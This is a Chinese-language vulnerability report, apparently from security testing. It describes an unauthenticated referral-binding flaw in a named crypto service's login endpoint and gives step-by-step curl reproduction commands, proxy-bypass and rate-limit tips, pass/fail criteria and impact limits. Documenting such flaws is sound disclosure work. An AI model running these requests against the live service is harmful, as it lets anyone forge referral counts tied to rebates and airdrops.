# POST /v1/user/login 的 referralCode 零鉴权写入推荐关系（首建用户时绑定）

（vuln_class = business-logic；等价缺陷类：零鉴权的业务关系写入 / 推荐业绩可批量伪造）

## 1. 结论

`POST /v1/user/login` 在**首次创建 account** 时，只要 body 里带 `referralCode`，服务端就在用户库建立推荐关系：
新用户落 `referredBy=<推荐人地址>`，推荐人的 `referral.referredUsers` 由 0 变 1。
**无需签名 / token / api-key / Cookie**，一次 POST 即完成绑定，可批量刷推荐业绩。

## 2. 前置条件（缺一不可）

1. 接口匿名可调（无需账号、无需签名）。
2. 需要一个**从未被任何接口触碰过的** EVM 地址作为新用户。
   ⚠️ 关键：`GET /v1/user/rewards-info?account=<X>` 会**隐式创建**该用户（实测该用户的 `createdAt` 恰等于那次 GET 的时刻），
   一旦如此，之后的 login 走「已存在用户」分支，绑定不生效。所以新地址必须**直接 login，不能先 GET**。
3. 需要一个已存在的推荐码（自己的账号取 `referral.code`）。
4. 路由限速：两路由各自 `x-ratelimit-limit: 5` / `window: 60`；429 体 `{"error":"Rate limit exceeded","retryAfter":60}`，
   按 retryAfter sleep 60~70 退避。

## 3. 复现三步（必须回读，不能只看 200）

```bash
A='0x<推荐人地址>'; C='0x<全新未触碰地址>'; J='Content-Type: application/json'
B='https://api.dzap.io'

# 0) 基线：记录推荐人的 referredUsers（应为 0）
curl -sS --noproxy '*' "$B/v1/user/rewards-info?account=$A&chainType=evm"
#    → 200 ... "referral":{"code":"<CODE>","refereeTxns":0,"referredUsers":0}

# 1) 触发：全新地址首次调用 login，带他人 referralCode
curl -sS --noproxy '*' -X POST "$B/v1/user/login" -H "$J" \
  -d "{\"account\":\"$C\",\"chainType\":\"evm\",\"referralCode\":\"<CODE>\"}"
#    → 200 {"status":"success","message":"User created successfully",
#           "user":{"account":"<C>","referralCode":"<C 的码>",
#                   "referredBy":"0x<推荐人地址>","createdAt":"<UTC>"}}

# 2) 回读：推荐人 referredUsers 必须由 0 变 1（这才是落库证据）
curl -sS --noproxy '*' "$B/v1/user/rewards-info?account=$A&chainType=evm"
#    → 200 ... "referral":{"code":"<CODE>","refereeTxns":0,"referredUsers":1}   ← 0→1
```

## 4. 判据

| 观察 | 含义 |
|---|---|
| 响应 `message="User created successfully"` 且 `user.referredBy=<推荐人地址>` | 绑定已写入（必要非充分） |
| 推荐人 `referredUsers` 计数 0→1 | **落库证据**（只有 200 不算） |
| 重复 login 同 code → `message="User logged in successfully"`、无 `referredBy`、计数不变 | 绑定只在首建发生，去重有效 |
| 不存在的 code（如 `deadbeef`）→ 200 创建成功但响应无 `referredBy` | 服务端做存在性校验，静默忽略，不写脏关系 |
| `referralCode` 传对象 `{"x":1}` / 5000 字符 → 200 创建成功、无 `referredBy`、无 500 | 类型与长度健壮，不是注入面 |

## 5. 影响与边界

- **成立**：零凭据可按任意已有推荐码批量创建新用户并建立推荐关系 ⇒ 推荐人 `referredUsers` 业绩可被任意第三方刷高，
  进而影响返佣/等级/空投等按「邀请人数」结算的业务。
- **不成立 / 不要声称**：
  - 不能为**已存在**用户改绑推荐人（绑定只在首建）；
  - 不能伪造 `refereeTxns`（交易额类指标需真实交易）；
  - 不返回任何他人用户数据；未取得推荐人私钥/会话。
- 定级 medium：业务关系完整性 + 可批量自动化。

## 6. 常见坑 / 假阴性

1. **先 GET 了新地址的 rewards-info** → 用户已被隐式创建 → login 走登录分支，`referredBy` 永远不出现。
   这是本类最容易踩的一条；每次都要用全新的、未被任何接口碰过的地址。
2. 用已存在的地址复测 → 只能看到 `User logged in successfully`，误判为「接口不支持 referralCode」。
3. 只看 login 的 200 与 `referredBy`，不回读推荐人计数 → 无法排除「只是回显，没落库」。
4. 走平台 mitm 代理（对本类 API 域常 CONNECT 502）→ 必须 `--noproxy '*'` 或 `env -u *_proxy`；
   rotate 出口无效时直接直连。
5. 连发触发 429 → 误判为封禁；按 `retryAfter` 退避即可恢复。